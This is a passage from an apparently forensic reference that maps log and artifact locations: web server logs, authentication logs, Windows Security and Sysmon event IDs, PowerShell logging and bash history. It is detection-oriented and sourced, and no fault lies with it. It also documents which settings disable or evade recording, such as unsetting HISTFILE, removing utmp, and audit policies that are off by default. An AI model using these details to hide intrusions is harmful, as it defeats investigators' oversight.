| SUSE (`apache2`) | `CustomLog /var/log/apache2/www.example.com-access_log common` in SUSE's example | "/var/log/apache2/error_log by default" | "It reads the default /etc/sysconfig/apache2 file. If the file is not present, or it is present but it does not set the APACHE_HTTPD_CONF variable, it reads /etc/apache2/httpd.conf." "/var/log/apache2/ is the default directory for Apache's log files." | ([SUSE: cha-apache2](https://documentation.suse.com/sles/15-SP6/html/SLES-all/cha-apache2.html)) |
| Alpine | not documented (Alpine Apache wiki page read: "Edit the configuration in /etc/apache2/" only) | not documented | `/etc/apache2/` | Alpine wiki Apache page ([Alpine wiki: Apache](https://wiki.alpinelinux.org/wiki/Apache)) |
| FreeBSD | not documented as a default; the Handbook's example greps `/var/log/httpd-access.log` | not documented | Handbook mentions `httpd.conf` | ([FreeBSD Handbook: network-servers](https://docs.freebsd.org/en/books/handbook/network-servers/)) (an example, not a stated default) |
| macOS | not documented in pages read (Apple's support page could not be read) | not documented | not documented | none |
| Windows builds | access log: not documented as a default on the Windows page; relative `CustomLog` paths are under ServerRoot; the page says "look in the error.log file in the logs subdirectory" | `logs\error.log` (default above) | `conf\httpd.conf` ("the configuration will be assumed to be conf\httpd.conf"); before the log is ready, "Windows Application Event Log" | ([Apache httpd: core](https://httpd.apache.org/docs/2.4/mod/core.html), [Apache httpd: logs](https://httpd.apache.org/docs/2.4/logs.html), [Apache httpd: windows](https://httpd.apache.org/docs/2.4/platform/windows.html)) |

Rotation: Apache's `rotatelogs` "creates the files /var/log/logfile.nnnn where nnnn is the system
time at which the log nominally starts" (its documented example). ([Apache httpd: rotatelogs](https://httpd.apache.org/docs/2.4/programs/rotatelogs.html)) Distribution
logrotate naming for Apache: not documented in the pages read. `logrotate(8)`: "Log files are
rotated count times before being removed" (`rotate count`), configuration "/etc/logrotate.conf";
the file-name pattern of rotated files is not stated in the lines read: not documented. ([man7: logrotate.8](https://man7.org/linux/man-pages/man8/logrotate.8.html))

#### nginx

Directives: `access_log path [format]`, `log_format`, `error_log`. Default format: "If the format is
not specified then the predefined "combined" format is used."
([nginx: ngx_http_log_module](https://nginx.org/en/docs/http/ngx_http_log_module.html)) Definition:
`'$remote_addr - $remote_user [$time_local] ' '"$request" $status $body_bytes_sent ' '"$http_referer" "$http_user_agent"'`.
([nginx: ngx_http_log_module](https://nginx.org/en/docs/http/ngx_http_log_module.html)) Build
defaults: `--http-log-path`: "By default the file is named prefix/logs/access.log.";
`--error-log-path`: "By default the file is named prefix/logs/error.log." and `--conf-path` default
"prefix/conf/nginx.conf". ([nginx: configure](https://nginx.org/en/docs/configure.html)) The
directive example is `access_log logs/access.log combined;`
([nginx: ngx_http_log_module](https://nginx.org/en/docs/http/ngx_http_log_module.html)).

| Family | Access log | Error log | Config file | Source |
| --- | --- | --- | --- | --- |
| Source build | `prefix/logs/access.log` (the prefix default is not stated on the lines read) | `prefix/logs/error.log` | `prefix/conf/nginx.conf`; `access_log` / `error_log` directives | ([nginx: configure](https://nginx.org/en/docs/configure.html)) |
| Generic docs | "access.log and error.log files in the directory /usr/local/nginx/logs or /var/log/nginx" | same | | ([nginx: beginners_guide](https://nginx.org/en/docs/beginners_guide.html)) |
| Debian / Ubuntu | not documented as a default (Debian `nginx(8)`: config "/etc/nginx/nginx.conf", "Error log file. stderr"; Ubuntu page read states no log path) | not documented | `/etc/nginx/nginx.conf` | Debian man page ([Debian man: nginx.8.en](https://manpages.debian.org/testing/nginx/nginx.8.en.html)); Ubuntu ([Ubuntu: install-nginx](https://documentation.ubuntu.com/server/how-to/web-services/install-nginx/)) |
| RHEL / Fedora / Rocky | Red Hat's example sets `access_log /var/log/nginx/example.com/access.log;` and `error_log /var/log/nginx/example.com/error.log;` in `/etc/nginx/nginx.conf`; the packaged default path is not stated | see left | `/etc/nginx/nginx.conf` ("By default, the /etc/nginx/nginx.conf file already contains a catch-all configuration") | ([Red Hat: nginx](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/deploying_web_servers_and_reverse_proxies/setting-up-and-configuring-nginx_deploying-web-servers-and-reverse-proxies)) |
| SUSE | not documented (SUSE's nginx page could not be read) | | | none |
| Alpine | Alpine wiki's example configuration has `access_log /var/log/nginx/access.log;` and `error_log /var/log/nginx/error.log warn;` in `/etc/nginx/nginx.conf` (an example the page tells the reader to write, not a stated default) | | `/etc/nginx/nginx.conf` | ([Alpine wiki: Nginx](https://wiki.alpinelinux.org/wiki/Nginx)) |
| FreeBSD, macOS | not documented in pages read | | | none |
| Windows | `logs\error.log` is where to look; "access_log logs/site.log;" example; "nginx/Windows uses the directory where it has been run as the prefix for relative paths in the configuration." So the start folder decides the path. Also "If the log file has not been created, the reason for this should be reported in the Windows Event Log." | `logs\error.log` | `conf\nginx.conf` under the prefix | ([nginx: windows](https://nginx.org/en/docs/windows.html)) |

Rotation: nginx's documentation of reopening logs: Debian `nginx(8)` lists "Reopen log files." as a
signal action. ([Debian man: nginx.8.en](https://manpages.debian.org/testing/nginx/nginx.8.en.html)) Distribution logrotate rules for nginx: not documented in the pages read.

#### IIS

- Configuration file: "ApplicationHost.config is the root file of the configuration system when you
  are using IIS 7 and above." "The location of the file is currently in the
  %windir%\system32\inetsrv\config directory." ([Microsoft Learn: introduction-to-applicationhostconfig](https://learn.microsoft.com/en-us/iis/get-started/planning-your-iis-architecture/introduction-to-applicationhostconfig))
- Directive: the `<logFile>` element, under `<siteDefaults>` (server-wide default) and under each
  `<site>`: "If the `<logFile>` element is configured in both the `<siteDefaults>` section and in
  the `<site>` section for a specific site, the configuration in the `<site>` section is used for
  that site."
  ([Microsoft Learn: site logFile](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/sites/site/logfile/), [Microsoft Learn: siteDefaults logFile](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/sites/sitedefaults/logfile/)) Attributes: `directory` ("The default value is %SystemDrive%\inetpub\logs\LogFiles."),
  `logFormat` ("The default value is W3C."), `period` ("The default value is Daily."),
  `localTimeRollover`, `enabled`. ([Microsoft Learn: siteDefaults logFile](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/sites/sitedefaults/logfile/), [Microsoft Learn: site logFile](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/sites/site/logfile/))
- Per-site naming: "If the One log file per property is set to Site (the out-of-box default), then
  you won't get s-sitename column in the log file by default, because the log file name property
  will contain the site ID instead."
  ([Microsoft Learn: site logFile](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/sites/site/logfile/))
  and "The default value is True, meaning that the s-sitename field contains the site ID."
  (`logSiteID`).
  ([Microsoft Learn: site logFile](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/sites/site/logfile/))
  The literal folder name `W3SVC<siteID>` and file name `u_exYYMMDD.log`: not documented on the
  pages read (grep for `W3SVC` and `u_ex` over the IIS logfile, site logfile, logging, and W3C pages
  found nothing).
- Formats: W3C is "customizable ASCII text-based format ... Fields are separated by spaces, and time
  is recorded in Coordinated Universal Time (UTC)"; IIS format is "a fixed ASCII text-based format
  ... Fields are separated by commas"; NCSA is "Common log file format".
  ([Microsoft Learn: siteDefaults logFile](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/sites/sitedefaults/logfile/),
  [Microsoft Learn: configure-logging-in-iis](https://learn.microsoft.com/en-us/iis/manage/provisioning-and-managing-iis/configure-logging-in-iis))
  Default fields (Date, Time, ClientIP, UserName, ServerIP, Method, UriStem, UriQuery, TimeTaken,
  HttpStatus, Win32Status, ServerPort, UserAgent, HttpSubStatus, Referer; plus BytesRecv and
  BytesSent on newer builds).
  ([Microsoft Learn: siteDefaults logFile](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/sites/sitedefaults/logfile/))
  Header lines such as
  `#Fields: date time c-ip cs-username s-ip s-port cs-method cs-uri-stem cs-uri-query sc-status cs(User-Agent)`
  name the columns actually logged in that file; non-printable characters in a field are replaced
  with "+".
  ([Microsoft Learn: w3c-logging](https://learn.microsoft.com/en-us/windows/win32/http/w3c-logging))
- Error log of the HTTP stack (HTTPERR): not documented in the pages read.

#### Caddy

- Access logging is opt-in per site: the `log` directive "Enables and configures HTTP request
  logging (also known as access logs)."
  ([Caddy: log](https://caddyserver.com/docs/caddyfile/directives/log)) Output default: "Default:
  stderr." Format: "Default: console if stderr is detected to be a terminal, json otherwise." Level
  default INFO. ([Caddy: log](https://caddyserver.com/docs/caddyfile/directives/log))
- File output is set with `output file <filename>`; rolled files "are renamed using the template
  `<name>-<timestamp>-<reason>.log`", for example `access-2026-01-30T22-15-42.123-size.log`; roll
  triggers are size or time. ([Caddy: log](https://caddyserver.com/docs/caddyfile/directives/log))
- Default JSON record fields (from Caddy's logging page example): `level`, `ts`, `logger`
  (`http.log.access`), `msg`, `request` (`remote_ip`, `remote_port`, `client_ip`, `proto`, `method`,
  `host`, `uri`, `headers`, `tls`), `bytes_read`, `user_id`, `duration`, `size`, `status`,
  `resp_headers`. ([Caddy: logging](https://caddyserver.com/docs/logging)) "By default, headers with potentially sensitive information (Cookie,
  Set-Cookie, Authorization and Proxy-Authorization) will be logged as REDACTED in access logs." ([Caddy: log](https://caddyserver.com/docs/caddyfile/directives/log))
- Under Linux with the official service files: "When running with our official service file,
  Caddy's output will be redirected to journalctl." (`journalctl -u caddy`); unit file usual place
  "/etc/systemd/system/caddy.service". ([Caddy: running](https://caddyserver.com/docs/running)) A default on-disk access-log path: not documented.
  Config file path (`Caddyfile` location per distribution): not documented in the pages read.

#### lighttpd

- Access log is off unless set: `accesslog.filename` "Default: disabled" (example
  `accesslog.filename = "/var/log/lighttpd.log"`); `accesslog.use-syslog` "Default: disabled".
  ([lighttpd: Docs_ModAccessLog](https://redmine.lighttpd.net/projects/lighttpd/wiki/Docs_ModAccessLog)) Piped logger: "name starts with a '|'". ([lighttpd: Docs_ModAccessLog](https://redmine.lighttpd.net/projects/lighttpd/wiki/Docs_ModAccessLog))
- Default format: `accesslog.format` "Default: "%h %V %u %t \"%r\" %>s %b \"%{Referer}i\"
  \"%{User-Agent}i\""". ([lighttpd: Docs_ModAccessLog](https://redmine.lighttpd.net/projects/lighttpd/wiki/Docs_ModAccessLog)) (`%V` is the host name.)
- Error log: `server.errorlog` "pathname of the error-log"; `server.errorlog-use-syslog`. ([lighttpd: Docs_ConfigurationOptions](https://redmine.lighttpd.net/projects/lighttpd/wiki/Docs_ConfigurationOptions))
- Distribution default paths and config file locations (for example `/etc/lighttpd/lighttpd.conf`):
  not documented on the pages read.

#### Tomcat (AccessLogValve)

- A `<Valve className="org.apache.catalina.valves.AccessLogValve" .../>` in `server.xml` (the valve
  page; the exact config-file name is not stated on the lines read: not documented here).
- `directory`: "If no directory attribute is specified, the default value is "logs" (relative to
  $CATALINA_BASE)." `prefix`: "the default value is "access_log"". `suffix`: default "" (none).
  `fileDateFormat`: "The default value is .yyyy-MM-dd." and "The file is rotated whenever the
  formatted timestamp changes." So the default file name has the shape `access_log.YYYY-MM-DD` in
  `$CATALINA_BASE/logs`. ([Tomcat: valve](https://tomcat.apache.org/tomcat-10.1-doc/config/valve.html))
- Formats: `pattern="common"` is `'%h %l %u %t "%r" %s %b'`; `combined` "appends the values of the
  Referer and User-Agent headers, each in double quotes, to the common pattern". ([Tomcat: valve](https://tomcat.apache.org/tomcat-10.1-doc/config/valve.html)) The default
  pattern when none is set: not stated on the lines read.
- Tomcat's own console log: "When running Tomcat on unixes, the console output is usually redirected
  to the file named catalina.out." ([Tomcat: logging](https://tomcat.apache.org/tomcat-10.1-doc/logging.html))

### Authentication logs

- sshd: "SyslogFacility ... The possible values are: DAEMON, USER, AUTH, LOCAL0, ... The default is
  AUTH." and "LogLevel ... The default is INFO." ([OpenBSD man: sshd_config](https://man.openbsd.org/sshd_config)) The syslog facilities `LOG_AUTH` and
  `LOG_AUTHPRIV` are both described as "security/authorization messages" (the second "(private)").
  ([man7: syslog.3](https://man7.org/linux/man-pages/man3/syslog.3.html)) The text of sshd messages (for example the accepted/failed wording) is not documented in
  `sshd(8)`/`sshd_config(5)`: not determined.
- PAM: "The session component of this module logs when a user logs in or leaves the system."
  (pam_unix) and the `quiet` option "Turns off informational messages namely messages about session
  open and close via syslog(3)."
  ([man7: pam_unix.8](https://man7.org/linux/man-pages/man8/pam_unix.8.html)) The PAM modules write
  through syslog; which file receives them is a syslog configuration question.
- rsyslog file names: Red Hat's documentation says "/var/log/secure - security and
  authentication-related messages and errors" and "/var/log/messages - all syslog messages except
  the following", also "/var/log/cron - log files related to periodically executed tasks".
  ([Red Hat: log files](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/configuring_basic_system_settings/assembly_troubleshooting-problems-using-log-files_configuring-basic-system-settings)) (RHEL 9 page.) Debian and Ubuntu `/var/log/auth.log`: not determined; the Debian Rsyslog wiki,
  Debian Reference chapters 3 and 9, and the Ubuntu OpenSSH and security pages were fetched and none
  states it. ([Debian wiki: Rsyslog](https://wiki.debian.org/Rsyslog), [Debian: ch03.en](https://www.debian.org/doc/manuals/debian-reference/ch03.en.html), [Ubuntu: openssh-server](https://documentation.ubuntu.com/server/how-to/security/openssh-server/))
- rsyslog line formats: reserved template names include "RSYSLOG_TraditionalFileFormat: Old style
  log file format" and "RSYSLOG_FileFormat: Modern logfile format with high-precision timestamps".
  ([rsyslog: templates](https://www.rsyslog.com/doc/configuration/templates.html)) Which template a
  given distribution uses for each file is not determined here.
- journald: storage "Storage=": "persistent" writes below `/var/log/journal`, "volatile" below
  `/run/log/journal`, and that "auto" behaves like "persistent" if the `/var/log/journal` directory
  exists, and "volatile" otherwise.
  ([freedesktop.org: journald.conf](https://www.freedesktop.org/software/systemd/man/latest/journald.conf.html))
  The default changed between versions. The systemd 258 page says "Defaults to "auto" in the
  default journal namespace"
  ([freedesktop.org: journald.conf, systemd 258](https://www.freedesktop.org/software/systemd/man/258/journald.conf.html)),
  and the systemd 259 page says "Defaults to "persistent" in the default journal namespace (this
  value is determined at compilation time)"
  ([freedesktop.org: journald.conf, systemd 259](https://www.freedesktop.org/software/systemd/man/259/journald.conf.html)).
- journal fields useful for logon records ([freedesktop.org: systemd.journal-fields](https://www.freedesktop.org/software/systemd/man/latest/systemd.journal-fields.html)): `MESSAGE=`, `PRIORITY=`, `SYSLOG_FACILITY=`,
  `SYSLOG_IDENTIFIER=`, `SYSLOG_PID=`, `_PID=`, `_UID=`, `_GID=`, `_COMM=`, `_EXE=`, `_CMDLINE=`,
  `_BOOT_ID=`, and `__REALTIME_TIMESTAMP=` ("microseconds since the epoch UTC").
- Binary login records: `/var/run/utmp` and `/var/log/wtmp` (utmp(5): "None of these programs
  creates the file, so if it is removed, record-keeping is turned off."), and "/var/log/lastlog"
  (lastlog(8)). ([man7: utmp.5](https://man7.org/linux/man-pages/man5/utmp.5.html), [man7: lastlog.8](https://man7.org/linux/man-pages/man8/lastlog.8.html)) `btmp` (failed logins): not determined from the pages read.
- auditd: "The default path is /var/log/audit/audit.log if not explicitly set." ([man7: auditd.conf.5](https://man7.org/linux/man-pages/man5/auditd.conf.5.html)) Audit rules and
  fields are not mapped here: not determined.
- macOS: sshd on macOS: "Quiet mode. Nothing is sent to the system log." (the `-q` option)
  ([Apple man page: sshd.8](https://keith.github.io/xcode-man-pages/sshd.8.html), a third-party copy
  of Apple's man page) shows it writes to the system log; macOS keeps the system log in the unified
  logging store (`.tracev3` files; `log show` "Shows contents of the system log datastore, archive
  or a specific tracev3 file").
  ([Apple man page: log.1](https://keith.github.io/xcode-man-pages/log.1.html), a third-party copy
  of Apple's man page) The on-disk directory of the store is not stated on the pages read: not
  determined.
- Windows: Security log, Microsoft Learn pages:
  - 4624 "An account was successfully logged on." Subcategory Audit Logon: "This event generates
    when a logon session is created (on destination machine)." ([Microsoft Learn: event-4624](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4624))
  - 4625 "An account failed to log on." ([Microsoft Learn: event-4625](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4625))
  - 4720 "A user account was created." Subcategory Audit User Account Management: "This event
    generates every time a new user object is created." ([Microsoft Learn: event-4720](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4720))
  - All Security events need the matching audit subcategory enabled. The default state of each
    subcategory is not stated on the event pages: not determined.
- Event log file location on Windows: "If the value is not specified, it defaults to
  %SystemRoot%\system32\winevt\logs\ followed by a file name that is based on the event log registry
  key name." ([Microsoft Learn: eventlog-key](https://learn.microsoft.com/en-us/windows/win32/eventlog/eventlog-key))

### Process creation

| OS | Record | Needs |
| --- | --- | --- |
| Windows | Security 4688 "A new process has been created." Fields include New Process Name, Creator Process ID, Creator Process Name, Process Command Line ([Microsoft Learn: event-4688](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4688)) | Audit subcategory "Audit Process Creation". Command line: "By default Process Command Line field is empty." It needs group policy "Include command line in process creation events". ([Microsoft Learn: event-4688](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4688)) |
| Windows | Security 4689 "A process has exited." ([Microsoft Learn: event-4689](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4689)) | "Audit Process Termination" |
| Windows | Sysmon Event ID 1 "Process creation": "The full command line provides context on the process execution." Log: `Applications and Services Logs/Microsoft/Windows/Sysmon/Operational`. ([Microsoft Learn: sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)) | Sysmon installed. `sysmon -accepteula -i` installs with default settings. |
| Linux | auditd records (not mapped here); journald `_COMM`, `_EXE`, `_CMDLINE` describe the process that wrote a log entry, not every process started ([freedesktop.org: systemd.journal-fields](https://www.freedesktop.org/software/systemd/man/latest/systemd.journal-fields.html)) | auditd rules, not default; not determined |
| macOS | not determined from Apple pages read | |

### Service install

- Windows Security 4697 "A service was installed in the system." Subcategory Audit Security System
  Extension; fields Service Name, Service File Name ("the fully rooted path to the file that the
  Service Control Manager will execute"), Service Type, Service Start Type, Service Account. ([Microsoft Learn: event-4697](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4697))
  Needs that subcategory enabled.
- Windows System log 7045 (Service Control Manager): no Microsoft Learn page found for it. Not
  cited.
- Registry: `CreateService` "installs it in the service control manager database by creating a key
  with the same name as the service under the following registry key:
  HKEY_LOCAL_MACHINE\System\CurrentControlSet\Services". ([Microsoft Learn: nf-winsvc-createservicea](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicea)) `ImagePath` is a value of that key.
- Sysmon Event ID 16 "ServiceConfigurationChange" is about Sysmon's own configuration, not service
  installs. ([Microsoft Learn: sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon))
- Linux: systemd unit files, see [Persistence locations](#persistence-locations). macOS: launchd
  plists, same section.

### Scheduled tasks

- Windows Security (subcategory Audit Other Object Access Events): 4698 "A scheduled task was
  created." (fields Task Name `\task_path\task_name`, Task Content = the XML of the task) ([Microsoft Learn: event-4698](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4698));
  4699 deleted ([Microsoft Learn: event-4699](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4699)); 4700 enabled ([Microsoft Learn: event-4700](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4700)); 4702 updated ([Microsoft Learn: event-4702](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4702)). All need that subcategory enabled.
- Windows Task Scheduler Operational log events (e.g. 106) and the on-disk task folder
  `C:\Windows\System32\Tasks`: no Microsoft Learn page found that states them. Not determined.
  Pages checked: Task Scheduler start page, schtasks. ([Microsoft Learn: task-scheduler-start-page](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-scheduler-start-page), [Microsoft Learn: schtasks](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks))
- Linux cron: "Cron searches /var/spool/cron for crontab files which are named after accounts in
  /etc/passwd", also `/etc/anacrontab`, `/etc/cron.d`, and `/etc/crontab` ("system crontab. Nowadays
  the file is empty by default."). ([man7: cron.8](https://man7.org/linux/man-pages/man8/cron.8.html)) crontab(5): "/etc/crontab main system crontab file.
  /var/spool/cron/ a directory for storing crontabs defined by users. /etc/cron.d/ a directory for
  storing system crontabs." ([man7: crontab.5](https://man7.org/linux/man-pages/man5/crontab.5.html)) cron logs to syslog: "/var/log/cron log" on the Red Hat family
  (see [Red Hat: log files](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/9/html/configuring_basic_system_settings/assembly_troubleshooting-problems-using-log-files_configuring-basic-system-settings), [man7: cron.8](https://man7.org/linux/man-pages/man8/cron.8.html)); the exact `cron` job-run message text is not documented: not determined.
  systemd timers: see [Persistence locations](#persistence-locations).
- macOS: launchd `StartInterval`, `StartCalendarInterval`, `WatchPaths` keys; "Like the Unix cron
  subsystem, any missing key of the StartCalendarInterval dictionary is treated as a wildcard". ([Apple: CreatingLaunchdJobs](https://developer.apple.com/library/archive/documentation/MacOSX/Conceptual/BPSystemStartup/Chapters/CreatingLaunchdJobs.html))
  The macOS crontab spool path: not determined.

### Script execution

PowerShell (Windows PowerShell 5.1 pages, `about_Logging`; PowerShell 7 pages differ):

- Script block logging: "When Script Block Logging is enabled, PowerShell logs the following events
  to the Microsoft-Windows-PowerShell/Operational log: EventId 4104 / 0x1008, Channel Operational,
  Level Verbose". ([Microsoft Learn: about_logging](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging)) "When you enable Script Block Logging, PowerShell records the content of all
  script blocks that it processes." ([Microsoft Learn: about_logging](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging)) It is not on by default: it is enabled by group policy
  ("Turn on PowerShell Script Block Logging") or the registry value `EnableScriptBlockLogging` under
  `PowerShell\ScriptBlockLogging`. ([Microsoft Learn: about_logging](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging))
- PowerShell 7: log `PowerShellCore/Operational`, same event id 4104; "Unlike Linux or macOS,
  Windows requires the event provider to be registered before events can be written to the event
  log."
  ([Microsoft Learn: about_logging_windows](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows))
- Module logging: "If you enable this policy setting and specify one or more modules, PowerShell
  records pipeline execution events for the specified modules in the Windows PowerShell log in Event
  Viewer." and "By default, the LogPipelineExecutionDetails property of all modules is set to
  $false." ([Microsoft Learn: about_group_policy_settings](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings?view=powershell-5.1)) The event ID (4103) is not stated on any page read: not cited.
- Sysmon and Security events record the PowerShell process, not the script text (see
  [Process creation](#process-creation)).
- Linux/macOS: PowerShell 7 on non-Windows platforms logs through syslog per
  `about_Logging_Non-Windows` (page not fetched): not determined.

### Named pipes

- Sysmon: "Event ID 17: PipeEvent (Pipe Created): This event generates when a named pipe is created.
  Malware often uses named pipes for interprocess communication." and "Event ID 18: PipeEvent (Pipe
  Connected): This event logs when a named pipe connection is made between a client and a server."
  ([Microsoft Learn: sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)) Needs Sysmon. Pipe events have a
  filter tag of their own (`PipeEvent`) in a Sysmon configuration; whether the default settings
  log them, the page does not say.
- Security 5145 "A network share object was checked to see whether client can be granted desired
  access." (Audit Detailed File Share): Share Name `\\*\IPC$`, "Relative Target Name: relative name
  of the accessed target file or folder", access mask "CreatePipeInstance - For a named pipe, the
  right to create a pipe."
  ([Microsoft Learn: event-5145](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-5145))
  This covers remote pipe access over SMB only. Needs the Audit Detailed File Share subcategory.
- Linux and macOS named pipes are filesystem objects (FIFOs); no OS event log of creation is
  documented in the pages read: not determined.

### File creation

- Sysmon "Event ID 11: FileCreate: File create operations are logged when a file is created or
  overwritten. This event is useful for monitoring autostart locations, like the Startup folder, as
  well as temporary and download directories". ([Microsoft Learn: sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)) Event 15 `FileCreateStreamHash` (alternate data
  streams) and 23/26 `FileDelete`/`FileDeleteDetected` also exist; event 23 "the deleted file is
  also saved in the ArchiveDirectory (which is C:\Sysmon by default)". ([Microsoft Learn: sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon))
- Security 4663 "An attempt was made to access an object." "This event generates only if object's
  SACL has required ACE to handle specific access right use." ([Microsoft Learn: event-4663](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4663)) and 4656 "A handle to an object
  was requested." ([Microsoft Learn: event-4656](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4656)) Both need object auditing and a SACL on the folder (no default SACL).
- Registry value change: 4657 "A registry value was modified.": "This event generates only if "Set
  Value" auditing is set in registry key's SACL." ([Microsoft Learn: event-4657](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4657))
- Linux and macOS: no default file-creation event log; auditd watch rules are not default and not
  mapped here: not determined.

### DNS queries

- Windows client: Sysmon "Event ID 22: DNSEvent (DNS query): This event is generated when a process
  executes a DNS query, whether the result is successful or fails, cached or not." ([Microsoft Learn: sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon)) Needs Sysmon.
  The built-in `Microsoft-Windows-DNS-Client/Operational` log: no Microsoft Learn page found for it:
  not determined.
- Windows DNS Server role (a server, not the client): "DNS audit logs are enabled by default" and
  "DNS analytical logs aren't enabled by default". ([Microsoft Learn: dns-logging-and-diagnostics](https://learn.microsoft.com/en-us/windows-server/networking/dns/dns-logging-and-diagnostics))
- Linux resolvers log queries only when asked: dnsmasq `--log-queries` ("Log the results of DNS
  queries handled by dnsmasq") ([dnsmasq: dnsmasq-man](https://thekelleys.org.uk/dnsmasq/docs/dnsmasq-man.html)); unbound `log-queries: <yes or no>` ("Prints one line per query
  to the log, with the log timestamp and IP address, name, type and class.") ([NLnet Labs: unbound.conf](https://nlnetlabs.nl/documentation/unbound/unbound.conf/)). systemd-resolved:
  `resolvectl log-level` changes its own log verbosity ([freedesktop.org: resolvectl](https://www.freedesktop.org/software/systemd/man/latest/resolvectl.html)); whether it logs each query name: not
  determined.
- macOS: not determined from Apple pages read.

### Execution records

- Prefetch: no Microsoft Learn page found that documents the Prefetch folder, file format or
  `EnablePrefetcher`. Microsoft Q&A results exist but are user posts, not vendor documentation, and
  are not cited. **Microsoft does not document it in the pages found.** Not determined.
- Amcache (`Amcache.hve`): same. Search found only Microsoft Q&A user posts. **Not documented by
  Microsoft in pages found.** Not determined.
- Shimcache/AppCompatCache, UserAssist, BAM, SRUM: not searched in vendor documentation; not
  determined.
- Windows event records of execution are in [Process creation](#process-creation) (4688, Sysmon 1).
- Linux: the closest documented records are `wtmp`/`utmp`/`lastlog` (logons,
  [Authentication logs](#authentication-logs)) and shell history ([Shells](#shells)); no system-wide
  "executed programs" file is documented in the pages read.
- macOS: not determined.

### Shells

Columns: startup files (system-wide and
per-user, login and interactive), history file and what moves it, when history is written, what
keeps commands out. "Not documented" means the manual named was read and says nothing.

| Shell | Startup files | History file and mover | When written | Kept out of history by default / switches |
| --- | --- | --- | --- | --- |
| bash | Login (or `--login`): "/etc/profile", then the first of "~/.bash_profile, ~/.bash_login, and ~/.profile"; on login shell exit "~/.bash_logout". Interactive non-login: "~/.bashrc". Non-interactive: `BASH_ENV`. Invoked as `sh`: "/etc/profile and ~/.profile". When run by sshd/rshd non-interactively: "~/.bashrc". ([man7: bash.1](https://man7.org/linux/man-pages/man1/bash.1.html)) A system-wide `bashrc` file (for example `/etc/bash.bashrc`): not documented in the manual page | `HISTFILE`: "Bash assigns a default value of ~/.bash_history. If HISTFILE is unset or null, the shell does not save the command history when it exits." ([GNU: Bash-Variables](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)) Size: `HISTSIZE`, `HISTFILESIZE` ([GNU: Bash-Variables](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html), [GNU: Bash-History-Facilities](https://www.gnu.org/software/bash/manual/html_node/Bash-History-Facilities.html)) | "When a shell with history enabled exits, Bash copies the last $HISTSIZE entries ... to the file named by $HISTFILE. If the histappend shell option is set ..., Bash appends the entries to the history file, otherwise it overwrites the history file." ([GNU: Bash-History-Facilities](https://www.gnu.org/software/bash/manual/html_node/Bash-History-Facilities.html)) Per session at exit, not per command. `history -a` appends the new lines now; `history -w` writes the list, overwriting. ([GNU: Bash-History-Builtins](https://www.gnu.org/software/bash/manual/html_node/Bash-History-Builtins.html)) Timestamps only with `HISTTIMEFORMAT` set. ([GNU: Bash-History-Facilities](https://www.gnu.org/software/bash/manual/html_node/Bash-History-Facilities.html)) | "If HISTCONTROL is unset, or does not include a valid value, bash saves all lines read by the shell parser on the history list, subject to the value of HISTIGNORE." So nothing is excluded by default. `ignorespace`, `ignoredups`, `ignoreboth`, `erasedups` are the switches. ([man7: bash.1](https://man7.org/linux/man-pages/man1/bash.1.html)) |
